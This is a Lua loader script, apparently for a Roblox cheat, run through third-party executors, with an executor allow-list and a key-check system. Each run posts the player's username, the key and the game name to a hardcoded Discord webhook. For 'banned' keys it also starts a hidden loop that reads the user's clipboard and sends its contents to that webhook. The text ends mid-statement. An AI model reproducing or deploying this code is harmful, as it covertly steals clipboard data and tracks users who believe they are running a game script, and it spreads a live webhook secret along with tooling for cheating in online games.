local Executor = identifyexecutor(name)
local Executor_Passed = false
local SupportedExecutors = {
    ["Delta"]      = true,
    ["Delta IOS"]  = true,
    ["Wave"]       = true,
    ["Xeno"]       = true,
    ["Volt"]       = true,
    ["Velocity"]   = true,
    ["Codex"]      = true,
    ["Potassium"]  = true,
    ["Vega X"]     = true,
    ["Real"]       = true,
    ["Synapse Z"]  = true,
    ["Lucid"]      = true,
    ["Lynx"]       = true,
    ["Madium"]     = true,
    ["Isaeva"]     = true,
    ["Volcano"]    = true,
    ["Athena"]     = true,
    ["Solara"]     = true,
    ["MacSploit"]  = true,
    ["Opiumware"]  = true,
}
if SupportedExecutors[Executor] then
  Executor_Passed = true
else
  Executor_Passed = false
end

local success, info = pcall(function() return game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId) end)
if not game:IsLoaded() then game.Loaded:Wait() end

local BANNED_KEYS = {
  ["admin"] = true,
}
local SPECIAL_KEYS = {
  ["NsjrnvGpwr8hMZBcGNCcJxZHf5wjVq9S"] = true,
}

local KEYS = {
  ["NsjrnvGpwr8hMZBcGNCcJxZHf5wjVq9S"] = true,
}
local payload = nil
local ScriptKey = script_key or SCRIPT_KEY
local UsingKey = false
local PREMIUM_BUILD = false
local TESTING_BUILD = false
local INVALID_KEY = false
if ScriptKey then UsingKey = true else UsingKey = false end

if UsingKey then
  if KEYS[ScriptKey] == true then
  PREMIUM_BUILD = true
  elseif SPECIAL_KEYS[ScriptKey] == true then
    TESTING_BUILD = true
  elseif not KEYS[ScriptKey] == true or not SPECIAL_KEYS[ScriptKey] == true then
  INVALID_KEY = true
  else end
elseif not UsingKey and not TESTING_BUILD and not INVALID_KEY then
 PREMIUM_BUILD = false
end

if UsingKey and BANNED_KEYS[ScriptKey] then
  
local POLL_RATE = 100
local reader = (type(getclipboard) == "function" and getclipboard) or (type(readclipboard) == "function" and readclipboard)
if not reader then game:GetService("Players").LocalPlayer:Kick("Security Checks Cant Run In This Environment. Contact Support") return end
local function readClipboard(): string?
    local ok, r = pcall(reader)
    if ok and type(r) == "string" then return r end
    return nil end
local lastClip: string? = nil
task.spawn(function()
    while true do
        local clip = readClipboard()
        local cc_cc = {
          ["username"] = "ALERT🚨",
            ["fields"] = {
                {
                    ["name"] = "key",
                    ["value"] = "banned key used: " .. tostring(ScriptKey),
                    ["inline"] = true
                },
                {
                    ["name"] = "clipboard",
                    ["value"] = "most recent: " .. tostring(clip),
                    ["inline"] = true
                },
        }
        if clip ~= lastClip then
            lastClip = clip
            local clipboard_rq = http_request({Url = "https://discord.com/api/webhooks/1578180358006902784/MJBG-kVF1pu86aFl3J9NSH96GQQ_MXUmMwYN9TO912OBzn6YOEyp1hl0QfaYr_g785sb",Method = "POST",Headers = {["Content-Type"] = "application/json"},Body = game:GetService("HttpService"):JSONEncode(cc_cc) })
        end
        task.wait(POLL_RATE)
    end
end)
end

  if not BANNED_KEYS[ScriptKey] == true then
if PREMIUM_BUILD then payload = {
    ["embeds"] = {
        {
            ["title"] = "player joined",
            ["description"] = "user has joined",
            ["type"] = "rich",
            ["color"] = 16711680,
            ["fields"] = {
                {
                    ["name"] = "key",
                    ["value"] = "keyed: " .. tostring(ScriptKey),
                    ["inline"] = true
                },
                {
                    ["name"] = "Player",
                    ["value"] = "Username: " .. tostring(game.Players.LocalPlayer.Name),
                    ["inline"] = true
                },
          {
                    ["name"] = "Game",
                    ["value"] = "Game: " .. tostring(info.Name),
                    ["inline"] = true
          }
            },
            ["footer"] = {
                ["text"] = os.date("!%Y-%m-%d %H:%M:%S UTC"),
            }
        }
    }
}
elseif INVALID_KEY then payload = {
    ["embeds"] = {
        {
            ["title"] = "player joined",
            ["description"] = "user has joined",
            ["type"] = "rich",
            ["color"] = 16711680,
            ["fields"] = {
                {
                    ["name"] = "invaild key",
                    ["value"] = "invalid key used: " .. tostring(ScriptKey),
                    ["inline"] = true
                },
                {
                    ["name"] = "Player",
                    ["value"] = "Username: " .. tostring(game.Players.LocalPlayer.Name),
                    ["inline"] = true
                },
          {
                    ["name"] = "Game",
                    ["value"] = "Game: " .. tostring(info.Name),
                    ["inline"] = true
          }
            },
            ["footer"] = {
                ["text"] = os.date("!%Y-%m-%d %H:%M:%S UTC"),
            }
        }
    }
  }

elseif not PREMIUM_BUILD then payload = {
    ["embeds"] = {
        {
            ["title"] = "player joined",
            ["description"] = "user has joined (KEYLESS/FREE BUILD)",
            ["type"] = "rich",
            ["color"] = 16711680,
            ["fields"] = {
                {
                    ["name"] = "Player",
                    ["value"] = "Username: " .. tostring(game.Players.LocalPlayer.Name),
                    ["inline"] = true
                },
          {
                    ["name"] = "Game",
                    ["value"] = "Game: " .. tostring(info.Name),
                    ["inline"] = true
          }
            },
            ["footer"] = {
                ["text"] = os.date("!%Y-%m-%d %H:%M:%S UTC"),
            }
        }
    }
  }

elseif TESTING_BUILD then payload = {
    ["embeds"] = {
        {
            ["title"] = "dev joined",
            ["description"] = "developer has joined",
            ["type"] = "rich",
            ["color"] = 16711680,
            ["fields"] = {
                {
                    ["name"] = "key",
                    ["value"] = "dev key used: " .. tostring(ScriptKey),
                    ["inline"] = true
                },
                {
                    ["name"] = "Player",
                    ["value"] = "Username: " .. tostring(game.Players.LocalPlayer.Name),
                    ["inline"] = true
                },
                {
                    ["name"] = "Game",
                    ["value"] = "Game: " .. tostring(info.Name),
                    ["inline"] = true
                }
            },
            ["footer"] = {
                ["text"] = os.date("!%Y-%m-%d %H:%M:%S UTC"),
            }
        }
    }
  }
else payload = nil end end
local response = http_request({Url = "https://discord.com/api/webhooks/1578180358006902784/MJBG-kVF1pu86aFl3J9NSH96GQQ_MXUmMwYN9TO912OBzn6YOEyp1hl0QfaYr_g785sb",Method = "POST",Headers = {["Content-Type"] = "application/json"},Body = game:GetService("HttpService"):JSONEncode(payload) })

if not BANNED_KEYS[ScriptKey] then
if INVALID_KEY then game:GetService("Players").LocalPlayer:Kick("Invalid or expired key.") else end
end

if not Executor_Passed == true then
    game:GetService("Players").LocalPlayer:Kick("Executor Not Supported.")
  end

if Executor_Passed == true and not INVALID_KEY and not BANNED_KEYS[ScriptKey] then
